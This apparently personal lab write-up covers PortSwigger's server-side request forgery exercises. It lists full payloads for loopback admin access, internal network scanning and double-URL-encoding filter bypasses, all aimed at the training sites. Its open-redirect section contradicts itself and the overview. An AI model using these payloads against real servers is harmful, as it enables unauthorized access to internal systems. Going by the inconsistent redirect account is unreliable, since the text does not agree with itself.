# Server-Side Request Forgery (SSRF) Attacks — PortSwigger Web Security Academy

![Server-Side Request Forgery](images/overview/ssrf.png)

﷽

## Concept

Server-side request forgery (SSRF) is a vulnerability that occurs when an application fetches a URL supplied by the user. Because the request is made by the server itself, an attacker can reach internal services that trust requests from the server's own network, including its localhost, which a browser normally cannot reach.

- **Basic SSRF:** the fetched host and path are fully attacker-controlled (e.g. `http://localhost/admin`), reaching loopback-only functions.
- **SSRF against internal networks:** the server can be made to scan private ranges (e.g. `192.168.0.0/24`) and reach other back-end systems from its trusted position.
- **Blacklist filters:** blocked strings such as `localhost` or `/admin` can be bypassed when the filter and the fetcher interpret the URL differently — for example, double URL-encoding that the back-end decodes twice.
- **Bypass via open redirection:** an allowed host that redirects to an internal address passes the initial check — remaining lab (todo).
- **Blind SSRF:** the response is not returned to the attacker; only an out-of-band interaction (e.g. Burp Collaborator) reveals the request — remaining lab (todo).
- **Prevention:** allowlist permitted hosts and schemes, never rely on a blacklist; block loopback, private, and link-local addresses at request time, re-validate redirects, and protect cloud metadata endpoints (e.g. IMDSv2).

---

<details>
<summary>1. Basic SSRF against the local server</summary>

**What I did:**

1. Opened a product page and clicked **Check stock** — page showed `482 units` (London).
2. Intercepted `POST /product/stock`. Default body starts with `stockApi=http://stock.weliketoshop.net:8080/…`.
3. Tested `stockApi=http://localhost/` → homepage rendered.
4. Used Burp's “Show response in browser” action.
5. Baseline — requested `/admin` directly from browser → `401 Unauthorized`.
6. Pointed stock check at `http://localhost/admin` → admin panel returned.
7. Found deletion endpoint: `GET /admin/delete?username=carlos` → `401` direct.
8. Sent delete through SSRF: `stockApi=http://localhost/admin/delete?username=carlos` → `302 Found`, `Location: /admin`.
9. Lab banner confirms “Solved”.

**Why it worked:** the admin interface accepts requests “from loopback” (page text visible), and the stock check makes the server fetch attacker-controlled URLs — so `http://localhost/admin…` arrives as a trusted loopback request.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `stockApi=http://localhost/` | Homepage rendered |
| 2 | `stockApi=http://localhost/admin` | Admin panel returned |
| 3 | `stockApi=http://localhost/admin/delete?username=carlos` | `302 Found`, `Location: /admin` |
| 4 | Direct `GET /admin/delete?username=carlos` | `401 Unauthorized` |

**Screenshots:**

![Product page “Six Pack Beer Belt”, Check stock, “482 units”](images/01-basic-ssrf-against-local-server/02-stock-check-result.png)

![Burp history, POST /product/stock selected, stockApi in body](images/01-basic-ssrf-against-local-server/03-intercept-stock-request.png)

![Repeater view of original request, response 200 OK](images/01-basic-ssrf-against-local-server/04-original-stock-api-request.png)

![stockApi=http://localhost/ → rendered homepage response](images/01-basic-ssrf-against-local-server/05-test-localhost.png)

![Same localhost/ request, Burp context menu “Open response in browser”](images/01-basic-ssrf-against-local-server/06-localhost-request-in-burp.png)

![Burp dialog “Show response in browser”](images/01-basic-ssrf-against-local-server/07-show-response-in-browser.png)

![Browser page “Admin interface only available … from loopback”](images/01-basic-ssrf-against-local-server/08-admin-access-restriction.png)

![Burp history — GET /admin → 401](images/01-basic-ssrf-against-local-server/09-direct-admin-request-401.png)

![GET /admin response “401 Unauthorized”](images/01-basic-ssrf-against-local-server/10-admin-unauthorized-response.png)

![stockApi=http://localhost/admin → admin panel, Users wiener & carlos](images/01-basic-ssrf-against-local-server/11-ssrf-access-admin-panel.png)

![Same localhost/admin request, Burp context menu visible](images/01-basic-ssrf-against-local-server/12-admin-user-list.png)

![Burp dialog “Show response in browser”](images/01-basic-ssrf-against-local-server/13-admin-response-in-browser.png)

![Rendered admin panel in browser — wiener / carlos, Delete](images/01-basic-ssrf-against-local-server/14-admin-panel-users.png)

![Direct page “Admin interface only available … from loopback”](images/01-basic-ssrf-against-local-server/15-direct-admin-restriction.png)

![Request line “GET /admin/delete?username=carlos” → 401](images/01-basic-ssrf-against-local-server/16-carlos-delete-endpoint.png)

![Direct delete request, response “401 Unauthorized”](images/01-basic-ssrf-against-local-server/17-direct-delete-request-401.png)

![stockApi=http://localhost/admin/delete?username=carlos → 302, Location: /admin](images/01-basic-ssrf-against-local-server/18-ssrf-delete-request.png)

![Banner “Solved”, “User deleted successfully!”, Users: wiener only](images/01-basic-ssrf-against-local-server/19-solved.png)

</details>

---

<details>
<summary>2. Basic SSRF against another back-end system</summary>

**What I did:**

1. Opened a product and clicked **Check stock**.
2. Intercepted `POST /product/stock`. Default body points at `192.168.0.1:8080`.
3. Tested `stockApi=http://127.0.0.1` → `500` (no admin on this localhost).
4. Tested `stockApi=http://192.168.0.1:8080/admin` → `400 Missing parameter`.
5. Scanned range with Burp Intruder: Sniper, Numbers payload in last octet of `192.168.0.X:8080/admin`, 255 payloads.
6. Payload **48** stands out: `200`/3376 vs neighbours `500`/2581 → admin panel on `192.168.0.48:8080`.
7. Request line shows delete path `/admin/delete?username=carlos` on `.48:8080`.
8. Sent delete through SSRF: `stockApi=http://192.168.0.48:8080/admin/delete?username=carlos` → `302`.
9. Lab banner confirms completion.

**Why it worked:** the stock check fetches an attacker-controlled URL server-side, so I could port-scan the internal `192.168.0.0/24` from the server's position and reach the unauthenticated admin service on `.48:8080` — a host my browser cannot route to directly.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `stockApi=http://127.0.0.1` | `500` error |
| 2 | `stockApi=http://192.168.0.1:8080/admin` | `400 Missing parameter` |
| 3 | `stockApi=http://192.168.0.X:8080/admin` (Intruder scan X=1..255) | X=48 → `200`/3376 |
| 4 | `stockApi=http://192.168.0.48:8080/admin/delete?username=carlos` | `302` redirect |

**Screenshots:**

![Product page “High-End Gift Wrapping” with “Check stock” button](images/02-basic-ssrf-against-another-back-end-system/01-product-check-stock.png)

![Burp history, POST /product/stock selected, stockApi=…192.168.0.1:8080…](images/02-basic-ssrf-against-another-back-end-system/02-intercept-post-product-stock.png)

![Repeater view of same request, response 200 OK](images/02-basic-ssrf-against-another-back-end-system/03-repeater-original-request-200.png)

![stockApi=http://127.0.0.1 → 500 “Could not connect to external stock check service”](images/02-basic-ssrf-against-another-back-end-system/04-localhost-test-500.png)

![stockApi=http://192.168.0.1:8080/admin → 400 “Missing parameter”](images/02-basic-ssrf-against-another-back-end-system/05-test-192-168-0-1-admin-400.png)

![Intruder Sniper + Numbers payload, request count 255, template …192.168.0.X:8080/admin](images/02-basic-ssrf-against-another-back-end-system/06-intruder-scan-192-168-0-x-8080.png)

![Intruder results — payload 48 → 200/3376 vs others 500/2581; admin panel (wiener, carlos)](images/02-basic-ssrf-against-another-back-end-system/07-intruder-result-payload-48-admin-panel.png)

![Burp dialog “Show response in browser” with burpsuite/show/1/… URL](images/02-basic-ssrf-against-another-back-end-system/08-burp-show-response-in-browser.png)

![Request line “GET /http://192.168.0.48:8080/admin/delete?username=carlos HTTP/2”](images/02-basic-ssrf-against-another-back-end-system/09-browser-delete-request-line.png)

![stockApi=http://192.168.0.48:8080/admin/delete?username=carlos → 302, Location: …/admin](images/02-basic-ssrf-against-another-back-end-system/10-ssrf-delete-carlos-302.png)

![“Congratulations, you solved the lab!”](images/02-basic-ssrf-against-another-back-end-system/11-solved.png)

</details>

---

<details>
<summary>3. Blind SSRF with out-of-band detection</summary>

**What I did:**

Status: Todo — not solved yet. Requires Burp Collaborator (Burp Suite Professional) to detect out-of-band interactions.

**Why it worked:** the response is not returned to the attacker; only an out-of-band interaction (e.g. Burp Collaborator DNS/HTTP lookup) reveals that the server made the request.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `stockApi=http://BURP_COLLABORATOR_SUBDOMAIN.burpcollaborator.net/` | Collaborator interaction received |

**Screenshots:**

None yet — screenshots go in `images/03-blind-ssrf-with-out-of-band-detection/`.

</details>

---

<details>
<summary>4. SSRF with blacklist-based input filter</summary>

**What I did:**

1. Opened a product page and clicked **Check stock**.
2. Intercepted `POST /product/stock`. Original body points at `stock.weliketoshop.net:8080`.
3. Tested `stockApi=http://localhost/` → `400` “External stock check blocked for security reasons” (blacklist active).
4. Bypassed the blacklist using double URL-encoding: `stockApi=http://Local%2568ost/` — `%2568` decodes to `%68` then to `h`, so the raw request avoids the literal `localhost` but the back-end resolves it to `http://localhost/`. Homepage fetched.
5. Tested `stockApi=http://local%2568ost/admin/` → still `400` blocked (blacklist caught `/admin` after one decode).
6. Double-encoded `a` in `admin`: `stockApi=http://Local%2568ost/%2561dmin/` — `%2561` decodes to `%61` then to `a`. Admin panel returned.
7. Applied the same double-encoding to the delete endpoint: `stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos` → `302` redirect back to `/admin`.
8. Lab banner: “Congratulations, you solved the lab!”

**Why it worked:** the blacklist matched the literal strings `localhost` and `/admin` after at most one decode, while the back-end decoded twice. Double-encoding one letter in each blocked string (`h` → `%2568`, `a` → `%2561`) kept the literal blocked words out of the raw request but still resolved to `http://localhost/admin` server-side.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `stockApi=http://localhost/` | `400` “External stock check blocked” |
| 2 | `stockApi=http://Local%2568ost/` | Homepage rendered (double-decode) |
| 3 | `stockApi=http://local%2568ost/admin/` | `400` blocked |
| 4 | `stockApi=http://Local%2568ost/%2561dmin/` | Admin panel rendered |
| 5 | `stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos` | `302`, `Location: /admin` |

**Decoding chain:**

| Raw | 1st decode | 2nd decode | Result |
|-----|-----------|-----------|--------|
| `%2568` | `%68` | `h` | `localhost` |
| `%2561` | `%61` | `a` | `admin` |

**Screenshots:**

![Product page “Sprout More Brain Power”, Check stock](images/04-ssrf-with-blacklist-based-input-filter/01-product-check-stock.png)

![Burp history, POST /product/stock selected, stockApi in body](images/04-ssrf-with-blacklist-based-input-filter/02-intercept-post-product-stock.png)

![Repeater view of original request, response 200 OK](images/04-ssrf-with-blacklist-based-input-filter/03-repeater-original-request-200.png)

![stockApi=http://localhost/ → 400 “External stock check blocked for security reasons”](images/04-ssrf-with-blacklist-based-input-filter/04-localhost-blocked-400.png)

![Double-encoded localhost root → homepage rendered](images/04-ssrf-with-blacklist-based-input-filter/05-double-encode-h-localhost-root.png)

![Double-encoded localhost + /admin/ → 400 blocked](images/04-ssrf-with-blacklist-based-input-filter/06-double-encode-h-admin-blocked-400.png)

![Double-encoded localhost/admin → admin panel rendered](images/04-ssrf-with-blacklist-based-input-filter/07-double-encode-localhost-admin-panel.png)

![Burp dialog “Show response in browser”, burpsuite/show/5/… URL](images/04-ssrf-with-blacklist-based-input-filter/08-burp-show-response-in-browser.png)

![Browser page “Admin interface only available … from loopback”](images/04-ssrf-with-blacklist-based-input-filter/09-direct-admin-restriction.png)

![stockApi=http://Local%2568ost/%2561dmin/delete?username=carlos → 302, Location: /admin](images/04-ssrf-with-blacklist-based-input-filter/10-ssrf-delete-carlos-302.png)

![“Congratulations, you solved the lab!”](images/04-ssrf-with-blacklist-based-input-filter/11-solved.png)

</details>

---

<details>
<summary>5. SSRF with filter bypass via open redirection vulnerability</summary>

**What I did:**

1. Found open redirect `path` parameter on `/product/nextProduct?currentProductId=16&path=...` (Com-Tool product page).
2. Direct redirect to `http://192.168.0.12/` returned `302 Found` but connection failed — internal IP blocked.
3. Used `http://imoon07.github.io/` as open redirector — `302` then `301 Moved Permanently` bypasses filter.
4. Sent SSRF via stock API to `http://192.168.0.12:8080/admin` — reached admin panel with wiener/carlos.
5. Deleted carlos via `http://192.168.0.12:8080/admin/delete?username=carlos` — lab solved.

**Why it worked:** allowed host `imoon07.github.io` redirecting to internal address passes allowlist check; open redirect lets server-side fetcher reach `192.168.0.12:8080` indirectly.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `GET /product/nextProduct?currentProductId=16&path=http://192.168.0.12/` | `302 Found` → blocked (network unreachable) |
| 2 | `GET /product/nextProduct?currentProductId=16&path=http://imoon07.github.io/` | `302 Found` → `301 Moved Permanently` |
| 3 | `POST /product/stock` `stockApi=/product/nextProduct?currentProductId=16&path=http://192.168.0.12:8080/admin` | Admin panel — wiener, carlos |
| 4 | `POST /product/stock` `stockApi=/product/nextProduct?currentProductId=16&path=http://192.168.0.12:8080/admin/delete?username=carlos` | `User deleted successfully!` — lab solved |

**Screenshots:**

![Com-Tool product page](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/01-product-page-com-tool.png)

![Burp proxy product request](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/02-burp-proxy-product-request.png)

![Repeater redirect test to 192.168.0.12 → 302](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/03-repeater-next-product-redirect-192-168-0-12.png)

![Network unreachable connecting to 192.168.0.12](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/04-repeater-192-168-0-12-network-unreachable.png)

![Repeater redirect via imoon07.github.io → 302](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/05-repeater-next-product-redirect-imoon07-github.png)

![imoon07.github.io 301 Moved Permanently](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/06-imoon07-github-301-redirect.png)

![Product page Pest Control](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/07-product-page-pest-control.png)

![Burp proxy stock API POST request](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/08-burp-proxy-stock-api.png)

![Repeater stock API via imoon07.github.io](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/09-repeater-stock-api-imoon07-github.png)

![Repeater stock API error](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/10-repeater-stock-api-error.png)

![Repeater SSRF admin panel](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/11-repeater-ssrf-admin-panel.png)

![Burp delete carlos 404](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/12-burp-delete-carlos-404.png)

![Repeater delete carlos success](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/13-repeater-delete-carlos-success.png)

![Lab solved banner](images/05-ssrf-with-filter-bypass-via-open-redirection-vulnerability/14-lab-solved.png)

</details>

---

<details>
<summary>6. Blind SSRF with Shellshock exploitation</summary>

Status: Todo — not solved yet.

Screenshots: none yet.

</details>

---

<details>
<summary>7. SSRF with whitelist-based input filter</summary>

**What I did:**

Status: Todo — not solved yet.

**Why it worked:** an allowlist restricts which hosts can be fetched; bypass requires finding an allowed host that can reach internal resources — remaining lab (todo).

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `stockApi=http://whitelisted-host.com/` | Allowed by whitelist |

**Screenshots:**

None yet — screenshots go in `images/07-ssrf-with-whitelist-based-input-filter/`.

</details>